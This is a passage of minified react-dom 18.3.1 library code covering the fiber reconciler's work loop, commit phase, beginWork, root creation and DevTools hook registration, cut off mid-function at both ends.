  if (n === 1) throw ((n = dr), zt(e, 0), ft(e, t), ye(e, K()), n);
  if (n === 6) throw Error(S(345));
  return (
    (e.finishedWork = e.current.alternate),
    (e.finishedLanes = t),
    Tt(e, me, Xe),
    ye(e, K()),
    null
  );
}
function uo(e, t) {
  var n = B;
  B |= 1;
  try {
    return e(t);
  } finally {
    ((B = n), B === 0 && ((jn = K() + 500), Il && Et()));
  }
}
function bt(e) {
  pt !== null && pt.tag === 0 && !(B & 6) && fn();
  var t = B;
  B |= 1;
  var n = Re.transition,
    r = F;
  try {
    if (((Re.transition = null), (F = 1), e)) return e();
  } finally {
    ((F = r), (Re.transition = n), (B = t), !(B & 6) && Et());
  }
}
function co() {
  ((je = sn.current), W(sn));
}
function zt(e, t) {
  ((e.finishedWork = null), (e.finishedLanes = 0));
  var n = e.timeoutHandle;
  if ((n !== -1 && ((e.timeoutHandle = -1), vh(n)), G !== null))
    for (n = G.return; n !== null; ) {
      var r = n;
      switch ((Hs(r), r.tag)) {
        case 1:
          ((r = r.type.childContextTypes), r != null && dl());
          break;
        case 3:
          (gn(), W(xe), W(ce), Zs());
          break;
        case 5:
          Js(r);
          break;
        case 4:
          gn();
          break;
        case 13:
          W(H);
          break;
        case 19:
          W(H);
          break;
        case 10:
          Ys(r.type._context);
          break;
        case 22:
        case 23:
          co();
      }
      n = n.return;
    }
  if (
    ((re = e),
    (G = e = kt(e.current, null)),
    (ie = je = t),
    (ee = 0),
    (dr = null),
    (oo = Al = Wt = 0),
    (me = qn = null),
    It !== null)
  ) {
    for (t = 0; t < It.length; t++)
      if (((n = It[t]), (r = n.interleaved), r !== null)) {
        n.interleaved = null;
        var i = r.next,
          s = n.pending;
        if (s !== null) {
          var o = s.next;
          ((s.next = i), (r.next = o));
        }
        n.pending = r;
      }
    It = null;
  }
  return e;
}
function Kc(e, t) {
  do {
    var n = G;
    try {
      if ((qs(), (qr.current = jl), yl)) {
        for (var r = V.memoizedState; r !== null; ) {
          var i = r.queue;
          (i !== null && (i.pending = null), (r = r.next));
        }
        yl = !1;
      }
      if (
        ((Ot = 0),
        (ne = Z = V = null),
        (Vn = !1),
        (ar = 0),
        (so.current = null),
        n === null || n.return === null)
      ) {
        ((ee = 1), (dr = t), (G = null));
        break;
      }
      e: {
        var s = e,
          o = n.return,
          a = n,
          u = t;
        if (
          ((t = ie),
          (a.flags |= 32768),
          u !== null && typeof u == "object" && typeof u.then == "function")
        ) {
          var c = u,
            h = a,
            f = h.tag;
          if (!(h.mode & 1) && (f === 0 || f === 11 || f === 15)) {
            var v = h.alternate;
            v
              ? ((h.updateQueue = v.updateQueue),
                (h.memoizedState = v.memoizedState),
                (h.lanes = v.lanes))
              : ((h.updateQueue = null), (h.memoizedState = null));
          }
          var y = ga(o);
          if (y !== null) {
            ((y.flags &= -257),
              ya(y, o, a, s, t),
              y.mode & 1 && xa(s, c, t),
              (t = y),
              (u = c));
            var j = t.updateQueue;
            if (j === null) {
              var g = new Set();
              (g.add(u), (t.updateQueue = g));
            } else j.add(u);
            break e;
          } else {
            if (!(t & 1)) {
              (xa(s, c, t), fo());
              break e;
            }
            u = Error(S(426));
          }
        } else if (b && a.mode & 1) {
          var k = ga(o);
          if (k !== null) {
            (!(k.flags & 65536) && (k.flags |= 256),
              ya(k, o, a, s, t),
              Vs(yn(u, a)));
            break e;
          }
        }
        ((s = u = yn(u, a)),
          ee !== 4 && (ee = 2),
          qn === null ? (qn = [s]) : qn.push(s),
          (s = o));
        do {
          switch (s.tag) {
            case 3:
              ((s.flags |= 65536), (t &= -t), (s.lanes |= t));
              var m = Tc(s, u, t);
              da(s, m);
              break e;
            case 1:
              a = u;
              var p = s.type,
                d = s.stateNode;
              if (
                !(s.flags & 128) &&
                (typeof p.getDerivedStateFromError == "function" ||
                  (d !== null &&
                    typeof d.componentDidCatch == "function" &&
                    (jt === null || !jt.has(d))))
              ) {
                ((s.flags |= 65536), (t &= -t), (s.lanes |= t));
                var w = $c(s, a, t);
                da(s, w);
                break e;
              }
          }
          s = s.return;
        } while (s !== null);
      }
      Jc(n);
    } catch (N) {
      ((t = N), G === n && n !== null && (G = n = n.return));
      continue;
    }
    break;
  } while (1);
}
function Xc() {
  var e = wl.current;
  return ((wl.current = jl), e === null ? jl : e);
}
function fo() {
  ((ee === 0 || ee === 3 || ee === 2) && (ee = 4),
    re === null || (!(Wt & 268435455) && !(Al & 268435455)) || ft(re, ie));
}
function Sl(e, t) {
  var n = B;
  B |= 2;
  var r = Xc();
  (re !== e || ie !== t) && ((Xe = null), zt(e, t));
  do
    try {
      Wh();
      break;
    } catch (i) {
      Kc(e, i);
    }
  while (1);
  if ((qs(), (B = n), (wl.current = r), G !== null)) throw Error(S(261));
  return ((re = null), (ie = 0), ee);
}
function Wh() {
  for (; G !== null; ) Gc(G);
}
function bh() {
  for (; G !== null && !hf(); ) Gc(G);
}
function Gc(e) {
  var t = ed(e.alternate, e, je);
  ((e.memoizedProps = e.pendingProps),
    t === null ? Jc(e) : (G = t),
    (so.current = null));
}
function Jc(e) {
  var t = e;
  do {
    var n = t.alternate;
    if (((e = t.return), t.flags & 32768)) {
      if (((n = Bh(n, t)), n !== null)) {
        ((n.flags &= 32767), (G = n));
        return;
      }
      if (e !== null)
        ((e.flags |= 32768), (e.subtreeFlags = 0), (e.deletions = null));
      else {
        ((ee = 6), (G = null));
        return;
      }
    } else if (((n = Ih(n, t, je)), n !== null)) {
      G = n;
      return;
    }
    if (((t = t.sibling), t !== null)) {
      G = t;
      return;
    }
    G = t = e;
  } while (t !== null);
  ee === 0 && (ee = 5);
}
function Tt(e, t, n) {
  var r = F,
    i = Re.transition;
  try {
    ((Re.transition = null), (F = 1), Uh(e, t, n, r));
  } finally {
    ((Re.transition = i), (F = r));
  }
  return null;
}
function Uh(e, t, n, r) {
  do fn();
  while (pt !== null);
  if (B & 6) throw Error(S(327));
  n = e.finishedWork;
  var i = e.finishedLanes;
  if (n === null) return null;
  if (((e.finishedWork = null), (e.finishedLanes = 0), n === e.current))
    throw Error(S(177));
  ((e.callbackNode = null), (e.callbackPriority = 0));
  var s = n.lanes | n.childLanes;
  if (
    (Nf(e, s),
    e === re && ((G = re = null), (ie = 0)),
    (!(n.subtreeFlags & 2064) && !(n.flags & 2064)) ||
      Fr ||
      ((Fr = !0),
      td(il, function () {
        return (fn(), null);
      })),
    (s = (n.flags & 15990) !== 0),
    n.subtreeFlags & 15990 || s)
  ) {
    ((s = Re.transition), (Re.transition = null));
    var o = F;
    F = 1;
    var a = B;
    ((B |= 4),
      (so.current = null),
      Fh(e, n),
      Qc(n, e),
      uh(Xi),
      (ol = !!Ki),
      (Xi = Ki = null),
      (e.current = n),
      Ah(n),
      pf(),
      (B = a),
      (F = o),
      (Re.transition = s));
  } else e.current = n;
  if (
    (Fr && ((Fr = !1), (pt = e), (Nl = i)),
    (s = e.pendingLanes),
    s === 0 && (jt = null),
    xf(n.stateNode),
    ye(e, K()),
    t !== null)
  )
    for (r = e.onRecoverableError, n = 0; n < t.length; n++)
      ((i = t[n]), r(i.value, { componentStack: i.stack, digest: i.digest }));
  if (kl) throw ((kl = !1), (e = vs), (vs = null), e);
  return (
    Nl & 1 && e.tag !== 0 && fn(),
    (s = e.pendingLanes),
    s & 1 ? (e === xs ? Yn++ : ((Yn = 0), (xs = e))) : (Yn = 0),
    Et(),
    null
  );
}
function fn() {
  if (pt !== null) {
    var e = Tu(Nl),
      t = Re.transition,
      n = F;
    try {
      if (((Re.transition = null), (F = 16 > e ? 16 : e), pt === null))
        var r = !1;
      else {
        if (((e = pt), (pt = null), (Nl = 0), B & 6)) throw Error(S(331));
        var i = B;
        for (B |= 4, P = e.current; P !== null; ) {
          var s = P,
            o = s.child;
          if (P.flags & 16) {
            var a = s.deletions;
            if (a !== null) {
              for (var u = 0; u < a.length; u++) {
                var c = a[u];
                for (P = c; P !== null; ) {
                  var h = P;
                  switch (h.tag) {
                    case 0:
                    case 11:
                    case 15:
                      Qn(8, h, s);
                  }
                  var f = h.child;
                  if (f !== null) ((f.return = h), (P = f));
                  else
                    for (; P !== null; ) {
                      h = P;
                      var v = h.sibling,
                        y = h.return;
                      if ((Uc(h), h === c)) {
                        P = null;
                        break;
                      }
                      if (v !== null) {
                        ((v.return = y), (P = v));
                        break;
                      }
                      P = y;
                    }
                }
              }
              var j = s.alternate;
              if (j !== null) {
                var g = j.child;
                if (g !== null) {
                  j.child = null;
                  do {
                    var k = g.sibling;
                    ((g.sibling = null), (g = k));
                  } while (g !== null);
                }
              }
              P = s;
            }
          }
          if (s.subtreeFlags & 2064 && o !== null) ((o.return = s), (P = o));
          else
            e: for (; P !== null; ) {
              if (((s = P), s.flags & 2048))
                switch (s.tag) {
                  case 0:
                  case 11:
                  case 15:
                    Qn(9, s, s.return);
                }
              var m = s.sibling;
              if (m !== null) {
                ((m.return = s.return), (P = m));
                break e;
              }
              P = s.return;
            }
        }
        var p = e.current;
        for (P = p; P !== null; ) {
          o = P;
          var d = o.child;
          if (o.subtreeFlags & 2064 && d !== null) ((d.return = o), (P = d));
          else
            e: for (o = p; P !== null; ) {
              if (((a = P), a.flags & 2048))
                try {
                  switch (a.tag) {
                    case 0:
                    case 11:
                    case 15:
                      Fl(9, a);
                  }
                } catch (N) {
                  q(a, a.return, N);
                }
              if (a === o) {
                P = null;
                break e;
              }
              var w = a.sibling;
              if (w !== null) {
                ((w.return = a.return), (P = w));
                break e;
              }
              P = a.return;
            }
        }
        if (
          ((B = i), Et(), Ve && typeof Ve.onPostCommitFiberRoot == "function")
        )
          try {
            Ve.onPostCommitFiberRoot(Pl, e);
          } catch {}
        r = !0;
      }
      return r;
    } finally {
      ((F = n), (Re.transition = t));
    }
  }
  return !1;
}
function Ta(e, t, n) {
  ((t = yn(n, t)),
    (t = Tc(e, t, 1)),
    (e = yt(e, t, 1)),
    (t = fe()),
    e !== null && (pr(e, 1, t), ye(e, t)));
}
function q(e, t, n) {
  if (e.tag === 3) Ta(e, e, n);
  else
    for (; t !== null; ) {
      if (t.tag === 3) {
        Ta(t, e, n);
        break;
      } else if (t.tag === 1) {
        var r = t.stateNode;
        if (
          typeof t.type.getDerivedStateFromError == "function" ||
          (typeof r.componentDidCatch == "function" &&
            (jt === null || !jt.has(r)))
        ) {
          ((e = yn(n, e)),
            (e = $c(t, e, 1)),
            (t = yt(t, e, 1)),
            (e = fe()),
            t !== null && (pr(t, 1, e), ye(t, e)));
          break;
        }
      }
      t = t.return;
    }
}
function Hh(e, t, n) {
  var r = e.pingCache;
  (r !== null && r.delete(t),
    (t = fe()),
    (e.pingedLanes |= e.suspendedLanes & n),
    re === e &&
      (ie & n) === n &&
      (ee === 4 || (ee === 3 && (ie & 130023424) === ie && 500 > K() - ao)
        ? zt(e, 0)
        : (oo |= n)),
    ye(e, t));
}
function Zc(e, t) {
  t === 0 &&
    (e.mode & 1
      ? ((t = Er), (Er <<= 1), !(Er & 130023424) && (Er = 4194304))
      : (t = 1));
  var n = fe();
  ((e = rt(e, t)), e !== null && (pr(e, t, n), ye(e, n)));
}
function Vh(e) {
  var t = e.memoizedState,
    n = 0;
  (t !== null && (n = t.retryLane), Zc(e, n));
}
function Qh(e, t) {
  var n = 0;
  switch (e.tag) {
    case 13:
      var r = e.stateNode,
        i = e.memoizedState;
      i !== null && (n = i.retryLane);
      break;
    case 19:
      r = e.stateNode;
      break;
    default:
      throw Error(S(314));
  }
  (r !== null && r.delete(t), Zc(e, n));
}
var ed;
ed = function (e, t, n) {
  if (e !== null)
    if (e.memoizedProps !== t.pendingProps || xe.current) ve = !0;
    else {
      if (!(e.lanes & n) && !(t.flags & 128)) return ((ve = !1), $h(e, t, n));
      ve = !!(e.flags & 131072);
    }
  else ((ve = !1), b && t.flags & 1048576 && lc(t, pl, t.index));
  switch (((t.lanes = 0), t.tag)) {
    case 2:
      var r = t.type;
      (Kr(e, t), (e = t.pendingProps));
      var i = mn(t, ce.current);
      (dn(t, n), (i = to(null, t, r, e, i, n)));
      var s = no();
      return (
        (t.flags |= 1),
        typeof i == "object" &&
        i !== null &&
        typeof i.render == "function" &&
        i.$$typeof === void 0
          ? ((t.tag = 1),
            (t.memoizedState = null),
            (t.updateQueue = null),
            ge(r) ? ((s = !0), fl(t)) : (s = !1),
            (t.memoizedState =
              i.state !== null && i.state !== void 0 ? i.state : null),
            Xs(t),
            (i.updater = zl),
            (t.stateNode = i),
            (i._reactInternals = t),
            is(t, r, e, n),
            (t = as(null, t, r, !0, s, n)))
          : ((t.tag = 0), b && s && Us(t), de(null, t, i, n), (t = t.child)),
        t
      );
    case 16:
      r = t.elementType;
      e: {
        switch (
          (Kr(e, t),
          (e = t.pendingProps),
          (i = r._init),
          (r = i(r._payload)),
          (t.type = r),
          (i = t.tag = Yh(r)),
          (e = Ie(r, e)),
          i)
        ) {
          case 0:
            t = os(null, t, r, e, n);
            break e;
          case 1:
            t = ka(null, t, r, e, n);
            break e;
          case 11:
            t = ja(null, t, r, e, n);
            break e;
          case 14:
            t = wa(null, t, r, Ie(r.type, e), n);
            break e;
        }
        throw Error(S(306, r, ""));
      }
      return t;
    case 0:
      return (
        (r = t.type),
        (i = t.pendingProps),
        (i = t.elementType === r ? i : Ie(r, i)),
        os(e, t, r, i, n)
      );
    case 1:
      return (
        (r = t.type),
        (i = t.pendingProps),
        (i = t.elementType === r ? i : Ie(r, i)),
        ka(e, t, r, i, n)
      );
    case 3:
      e: {
        if ((Fc(t), e === null)) throw Error(S(387));
        ((r = t.pendingProps),
          (s = t.memoizedState),
          (i = s.element),
          cc(e, t),
          xl(t, r, null, n));
        var o = t.memoizedState;
        if (((r = o.element), s.isDehydrated))
          if (
            ((s = {
              element: r,
              isDehydrated: !1,
              cache: o.cache,
              pendingSuspenseBoundaries: o.pendingSuspenseBoundaries,
              transitions: o.transitions,
            }),
            (t.updateQueue.baseState = s),
            (t.memoizedState = s),
            t.flags & 256)
          ) {
            ((i = yn(Error(S(423)), t)), (t = Na(e, t, r, n, i)));
            break e;
          } else if (r !== i) {
            ((i = yn(Error(S(424)), t)), (t = Na(e, t, r, n, i)));
            break e;
          } else
            for (
              we = gt(t.stateNode.containerInfo.firstChild),
                ke = t,
                b = !0,
                ze = null,
                n = ac(t, null, r, n),
                t.child = n;
              n;
            )
              ((n.flags = (n.flags & -3) | 4096), (n = n.sibling));
        else {
          if ((vn(), r === i)) {
            t = lt(e, t, n);
            break e;
          }
          de(e, t, r, n);
        }
        t = t.child;
      }
      return t;
    case 5:
      return (
        dc(t),
        e === null && ns(t),
        (r = t.type),
        (i = t.pendingProps),
        (s = e !== null ? e.memoizedProps : null),
        (o = i.children),
        Gi(r, i) ? (o = null) : s !== null && Gi(r, s) && (t.flags |= 32),
        zc(e, t),
        de(e, t, o, n),
        t.child
      );
    case 6:
      return (e === null && ns(t), null);
    case 13:
      return Ac(e, t, n);
    case 4:
      return (
        Gs(t, t.stateNode.containerInfo),
        (r = t.pendingProps),
        e === null ? (t.child = xn(t, null, r, n)) : de(e, t, r, n),
        t.child
      );
    case 11:
      return (
        (r = t.type),
        (i = t.pendingProps),
        (i = t.elementType === r ? i : Ie(r, i)),
        ja(e, t, r, i, n)
      );
    case 7:
      return (de(e, t, t.pendingProps, n), t.child);
    case 8:
      return (de(e, t, t.pendingProps.children, n), t.child);
    case 12:
      return (de(e, t, t.pendingProps.children, n), t.child);
    case 10:
      e: {
        if (
          ((r = t.type._context),
          (i = t.pendingProps),
          (s = t.memoizedProps),
          (o = i.value),
          A(ml, r._currentValue),
          (r._currentValue = o),
          s !== null)
        )
          if (De(s.value, o)) {
            if (s.children === i.children && !xe.current) {
              t = lt(e, t, n);
              break e;
            }
          } else
            for (s = t.child, s !== null && (s.return = t); s !== null; ) {
              var a = s.dependencies;
              if (a !== null) {
                o = s.child;
                for (var u = a.firstContext; u !== null; ) {
                  if (u.context === r) {
                    if (s.tag === 1) {
                      ((u = et(-1, n & -n)), (u.tag = 2));
                      var c = s.updateQueue;
                      if (c !== null) {
                        c = c.shared;
                        var h = c.pending;
                        (h === null
                          ? (u.next = u)
                          : ((u.next = h.next), (h.next = u)),
                          (c.pending = u));
                      }
                    }
                    ((s.lanes |= n),
                      (u = s.alternate),
                      u !== null && (u.lanes |= n),
                      rs(s.return, n, t),
                      (a.lanes |= n));
                    break;
                  }
                  u = u.next;
                }
              } else if (s.tag === 10) o = s.type === t.type ? null : s.child;
              else if (s.tag === 18) {
                if (((o = s.return), o === null)) throw Error(S(341));
                ((o.lanes |= n),
                  (a = o.alternate),
                  a !== null && (a.lanes |= n),
                  rs(o, n, t),
                  (o = s.sibling));
              } else o = s.child;
              if (o !== null) o.return = s;
              else
                for (o = s; o !== null; ) {
                  if (o === t) {
                    o = null;
                    break;
                  }
                  if (((s = o.sibling), s !== null)) {
                    ((s.return = o.return), (o = s));
                    break;
                  }
                  o = o.return;
                }
              s = o;
            }
        (de(e, t, i.children, n), (t = t.child));
      }
      return t;
    case 9:
      return (
        (i = t.type),
        (r = t.pendingProps.children),
        dn(t, n),
        (i = Me(i)),
        (r = r(i)),
        (t.flags |= 1),
        de(e, t, r, n),
        t.child
      );
    case 14:
      return (
        (r = t.type),
        (i = Ie(r, t.pendingProps)),
        (i = Ie(r.type, i)),
        wa(e, t, r, i, n)
      );
    case 15:
      return Ic(e, t, t.type, t.pendingProps, n);
    case 17:
      return (
        (r = t.type),
        (i = t.pendingProps),
        (i = t.elementType === r ? i : Ie(r, i)),
        Kr(e, t),
        (t.tag = 1),
        ge(r) ? ((e = !0), fl(t)) : (e = !1),
        dn(t, n),
        Mc(t, r, i),
        is(t, r, i, n),
        as(null, t, r, !0, e, n)
      );
    case 19:
      return Dc(e, t, n);
    case 22:
      return Bc(e, t, n);
  }
  throw Error(S(156, t.tag));
};
function td(e, t) {
  return Lu(e, t);
}
function qh(e, t, n, r) {
  ((this.tag = e),
    (this.key = n),
    (this.sibling =
      this.child =
      this.return =
      this.stateNode =
      this.type =
      this.elementType =
        null),
    (this.index = 0),
    (this.ref = null),
    (this.pendingProps = t),
    (this.dependencies =
      this.memoizedState =
      this.updateQueue =
      this.memoizedProps =
        null),
    (this.mode = r),
    (this.subtreeFlags = this.flags = 0),
    (this.deletions = null),
    (this.childLanes = this.lanes = 0),
    (this.alternate = null));
}
function Pe(e, t, n, r) {
  return new qh(e, t, n, r);
}
function ho(e) {
  return ((e = e.prototype), !(!e || !e.isReactComponent));
}
function Yh(e) {
  if (typeof e == "function") return ho(e) ? 1 : 0;
  if (e != null) {
    if (((e = e.$$typeof), e === Ms)) return 11;
    if (e === Ts) return 14;
  }
  return 2;
}
function kt(e, t) {
  var n = e.alternate;
  return (
    n === null
      ? ((n = Pe(e.tag, t, e.key, e.mode)),
        (n.elementType = e.elementType),
        (n.type = e.type),
        (n.stateNode = e.stateNode),
        (n.alternate = e),
        (e.alternate = n))
      : ((n.pendingProps = t),
        (n.type = e.type),
        (n.flags = 0),
        (n.subtreeFlags = 0),
        (n.deletions = null)),
    (n.flags = e.flags & 14680064),
    (n.childLanes = e.childLanes),
    (n.lanes = e.lanes),
    (n.child = e.child),
    (n.memoizedProps = e.memoizedProps),
    (n.memoizedState = e.memoizedState),
    (n.updateQueue = e.updateQueue),
    (t = e.dependencies),
    (n.dependencies =
      t === null ? null : { lanes: t.lanes, firstContext: t.firstContext }),
    (n.sibling = e.sibling),
    (n.index = e.index),
    (n.ref = e.ref),
    n
  );
}
function Jr(e, t, n, r, i, s) {
  var o = 2;
  if (((r = e), typeof e == "function")) ho(e) && (o = 1);
  else if (typeof e == "string") o = 5;
  else
    e: switch (e) {
      case Kt:
        return Ft(n.children, i, s, t);
      case Rs:
        ((o = 8), (i |= 8));
        break;
      case Pi:
        return (
          (e = Pe(12, n, t, i | 2)),
          (e.elementType = Pi),
          (e.lanes = s),
          e
        );
      case Ri:
        return ((e = Pe(13, n, t, i)), (e.elementType = Ri), (e.lanes = s), e);
      case Mi:
        return ((e = Pe(19, n, t, i)), (e.elementType = Mi), (e.lanes = s), e);
      case du:
        return Dl(n, i, s, t);
      default:
        if (typeof e == "object" && e !== null)
          switch (e.$$typeof) {
            case uu:
              o = 10;
              break e;
            case cu:
              o = 9;
              break e;
            case Ms:
              o = 11;
              break e;
            case Ts:
              o = 14;
              break e;
            case ut:
              ((o = 16), (r = null));
              break e;
          }
        throw Error(S(130, e == null ? e : typeof e, ""));
    }
  return (
    (t = Pe(o, n, t, i)),
    (t.elementType = e),
    (t.type = r),
    (t.lanes = s),
    t
  );
}
function Ft(e, t, n, r) {
  return ((e = Pe(7, e, r, t)), (e.lanes = n), e);
}
function Dl(e, t, n, r) {
  return (
    (e = Pe(22, e, r, t)),
    (e.elementType = du),
    (e.lanes = n),
    (e.stateNode = { isHidden: !1 }),
    e
  );
}
function ji(e, t, n) {
  return ((e = Pe(6, e, null, t)), (e.lanes = n), e);
}
function wi(e, t, n) {
  return (
    (t = Pe(4, e.children !== null ? e.children : [], e.key, t)),
    (t.lanes = n),
    (t.stateNode = {
      containerInfo: e.containerInfo,
      pendingChildren: null,
      implementation: e.implementation,
    }),
    t
  );
}
function Kh(e, t, n, r, i) {
  ((this.tag = t),
    (this.containerInfo = e),
    (this.finishedWork =
      this.pingCache =
      this.current =
      this.pendingChildren =
        null),
    (this.timeoutHandle = -1),
    (this.callbackNode = this.pendingContext = this.context = null),
    (this.callbackPriority = 0),
    (this.eventTimes = ti(0)),
    (this.expirationTimes = ti(-1)),
    (this.entangledLanes =
      this.finishedLanes =
      this.mutableReadLanes =
      this.expiredLanes =
      this.pingedLanes =
      this.suspendedLanes =
      this.pendingLanes =
        0),
    (this.entanglements = ti(0)),
    (this.identifierPrefix = r),
    (this.onRecoverableError = i),
    (this.mutableSourceEagerHydrationData = null));
}
function po(e, t, n, r, i, s, o, a, u) {
  return (
    (e = new Kh(e, t, n, a, u)),
    t === 1 ? ((t = 1), s === !0 && (t |= 8)) : (t = 0),
    (s = Pe(3, null, null, t)),
    (e.current = s),
    (s.stateNode = e),
    (s.memoizedState = {
      element: r,
      isDehydrated: n,
      cache: null,
      transitions: null,
      pendingSuspenseBoundaries: null,
    }),
    Xs(s),
    e
  );
}
function Xh(e, t, n) {
  var r = 3 < arguments.length && arguments[3] !== void 0 ? arguments[3] : null;
  return {
    $$typeof: Yt,
    key: r == null ? null : "" + r,
    children: e,
    containerInfo: t,
    implementation: n,
  };
}
function nd(e) {
  if (!e) return St;
  e = e._reactInternals;
  e: {
    if (Ht(e) !== e || e.tag !== 1) throw Error(S(170));
    var t = e;
    do {
      switch (t.tag) {
        case 3:
          t = t.stateNode.context;
          break e;
        case 1:
          if (ge(t.type)) {
            t = t.stateNode.__reactInternalMemoizedMergedChildContext;
            break e;
          }
      }
      t = t.return;
    } while (t !== null);
    throw Error(S(171));
  }
  if (e.tag === 1) {
    var n = e.type;
    if (ge(n)) return nc(e, n, t);
  }
  return t;
}
function rd(e, t, n, r, i, s, o, a, u) {
  return (
    (e = po(n, r, !0, e, i, s, o, a, u)),
    (e.context = nd(null)),
    (n = e.current),
    (r = fe()),
    (i = wt(n)),
    (s = et(r, i)),
    (s.callback = t ?? null),
    yt(n, s, i),
    (e.current.lanes = i),
    pr(e, i, r),
    ye(e, r),
    e
  );
}
function Ol(e, t, n, r) {
  var i = t.current,
    s = fe(),
    o = wt(i);
  return (
    (n = nd(n)),
    t.context === null ? (t.context = n) : (t.pendingContext = n),
    (t = et(s, o)),
    (t.payload = { element: e }),
    (r = r === void 0 ? null : r),
    r !== null && (t.callback = r),
    (e = yt(i, t, o)),
    e !== null && (Ae(e, i, o, s), Qr(e, i, o)),
    o
  );
}
function Cl(e) {
  if (((e = e.current), !e.child)) return null;
  switch (e.child.tag) {
    case 5:
      return e.child.stateNode;
    default:
      return e.child.stateNode;
  }
}
function $a(e, t) {
  if (((e = e.memoizedState), e !== null && e.dehydrated !== null)) {
    var n = e.retryLane;
    e.retryLane = n !== 0 && n < t ? n : t;
  }
}
function mo(e, t) {
  ($a(e, t), (e = e.alternate) && $a(e, t));
}
function Gh() {
  return null;
}
var ld =
  typeof reportError == "function"
    ? reportError
    : function (e) {
        console.error(e);
      };
function vo(e) {
  this._internalRoot = e;
}
Wl.prototype.render = vo.prototype.render = function (e) {
  var t = this._internalRoot;
  if (t === null) throw Error(S(409));
  Ol(e, t, null, null);
};
Wl.prototype.unmount = vo.prototype.unmount = function () {
  var e = this._internalRoot;
  if (e !== null) {
    this._internalRoot = null;
    var t = e.containerInfo;
    (bt(function () {
      Ol(null, e, null, null);
    }),
      (t[nt] = null));
  }
};
function Wl(e) {
  this._internalRoot = e;
}
Wl.prototype.unstable_scheduleHydration = function (e) {
  if (e) {
    var t = Bu();
    e = { blockedOn: null, target: e, priority: t };
    for (var n = 0; n < dt.length && t !== 0 && t < dt[n].priority; n++);
    (dt.splice(n, 0, e), n === 0 && Fu(e));
  }
};
function xo(e) {
  return !(!e || (e.nodeType !== 1 && e.nodeType !== 9 && e.nodeType !== 11));
}
function bl(e) {
  return !(
    !e ||
    (e.nodeType !== 1 &&
      e.nodeType !== 9 &&
      e.nodeType !== 11 &&
      (e.nodeType !== 8 || e.nodeValue !== " react-mount-point-unstable "))
  );
}
function Ia() {}
function Jh(e, t, n, r, i) {
  if (i) {
    if (typeof r == "function") {
      var s = r;
      r = function () {
        var c = Cl(o);
        s.call(c);
      };
    }
    var o = rd(t, r, e, 0, null, !1, !1, "", Ia);
    return (
      (e._reactRootContainer = o),
      (e[nt] = o.current),
      rr(e.nodeType === 8 ? e.parentNode : e),
      bt(),
      o
    );
  }
  for (; (i = e.lastChild); ) e.removeChild(i);
  if (typeof r == "function") {
    var a = r;
    r = function () {
      var c = Cl(u);
      a.call(c);
    };
  }
  var u = po(e, 0, !1, null, null, !1, !1, "", Ia);
  return (
    (e._reactRootContainer = u),
    (e[nt] = u.current),
    rr(e.nodeType === 8 ? e.parentNode : e),
    bt(function () {
      Ol(t, u, n, r);
    }),
    u
  );
}
function Ul(e, t, n, r, i) {
  var s = n._reactRootContainer;
  if (s) {
    var o = s;
    if (typeof i == "function") {
      var a = i;
      i = function () {
        var u = Cl(o);
        a.call(u);
      };
    }
    Ol(t, o, e, i);
  } else o = Jh(n, t, e, i, r);
  return Cl(o);
}
$u = function (e) {
  switch (e.tag) {
    case 3:
      var t = e.stateNode;
      if (t.current.memoizedState.isDehydrated) {
        var n = An(t.pendingLanes);
        n !== 0 &&
          (Bs(t, n | 1), ye(t, K()), !(B & 6) && ((jn = K() + 500), Et()));
      }
      break;
    case 13:
      (bt(function () {
        var r = rt(e, 1);
        if (r !== null) {
          var i = fe();
          Ae(r, e, 1, i);
        }
      }),
        mo(e, 1));
  }
};
zs = function (e) {
  if (e.tag === 13) {
    var t = rt(e, 134217728);
    if (t !== null) {
      var n = fe();
      Ae(t, e, 134217728, n);
    }
    mo(e, 134217728);
  }
};
Iu = function (e) {
  if (e.tag === 13) {
    var t = wt(e),
      n = rt(e, t);
    if (n !== null) {
      var r = fe();
      Ae(n, e, t, r);
    }
    mo(e, t);
  }
};
Bu = function () {
  return F;
};
zu = function (e, t) {
  var n = F;
  try {
    return ((F = e), t());
  } finally {
    F = n;
  }
};
Wi = function (e, t, n) {
  switch (t) {
    case "input":
      if ((Ii(e, n), (t = n.name), n.type === "radio" && t != null)) {
        for (n = e; n.parentNode; ) n = n.parentNode;
        for (
          n = n.querySelectorAll(
            "input[name=" + JSON.stringify("" + t) + '][type="radio"]',
          ),
            t = 0;
          t < n.length;
          t++
        ) {
          var r = n[t];
          if (r !== e && r.form === e.form) {
            var i = $l(r);
            if (!i) throw Error(S(90));
            (hu(r), Ii(r, i));
          }
        }
      }
      break;
    case "textarea":
      mu(e, n);
      break;
    case "select":
      ((t = n.value), t != null && on(e, !!n.multiple, t, !1));
  }
};
ku = uo;
Nu = bt;
var Zh = { usingClientEntryPoint: !1, Events: [vr, Zt, $l, ju, wu, uo] },
  In = {
    findFiberByHostInstance: $t,
    bundleType: 0,
    version: "18.3.1",
    rendererPackageName: "react-dom",
  },
  ep = {
    bundleType: In.bundleType,
    version: In.version,
    rendererPackageName: In.rendererPackageName,
    rendererConfig: In.rendererConfig,
    overrideHookState: null,
    overrideHookStateDeletePath: null,
    overrideHookStateRenamePath: null,
    overrideProps: null,
    overridePropsDeletePath: null,
    overridePropsRenamePath: null,
    setErrorHandler: null,
    setSuspenseHandler: null,
    scheduleUpdate: null,
    currentDispatcherRef: st.ReactCurrentDispatcher,
    findHostInstanceByFiber: function (e) {
      return ((e = _u(e)), e === null ? null : e.stateNode);
    },
    findFiberByHostInstance: In.findFiberByHostInstance || Gh,
    findHostInstancesForRefresh: null,
    scheduleRefresh: null,
    scheduleRoot: null,
    setRefreshHandler: null,
    getCurrentFiber: null,
    reconcilerVersion: "18.3.1-next-f1338f8080-20240426",
  };
if (typeof __REACT_DEVTOOLS_GLOBAL_HOOK__ < "u") {
  var Ar = __REACT_DEVTOOLS_GLOBAL_HOOK__;
  if (!Ar.isDisabled && Ar.supportsFiber)
    try {
      ((Pl = Ar.inject(ep)), (Ve = Ar));
    } catch {}
}
Se.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED = Zh;
Se.createPortal = function (e, t) {
  var n = 2 < arguments.length && arguments[2] !== void 0 ? arguments[2] : null;
  if (!xo(t)) throw Error(S(200));
  return Xh(e, t, null, n);
};
Se.createRoot = function (e, t) {
  if (!xo(e)) throw Error(S(299));
  var n = !1,
    r = "",
    i = ld;
  return (
    t != null &&
      (t.unstable_strictMode === !0 && (n = !0),
      t.identifierPrefix !== void 0 && (r = t.identifierPrefix),
      t.onRecoverableError !== void 0 && (i = t.onRecoverableError)),
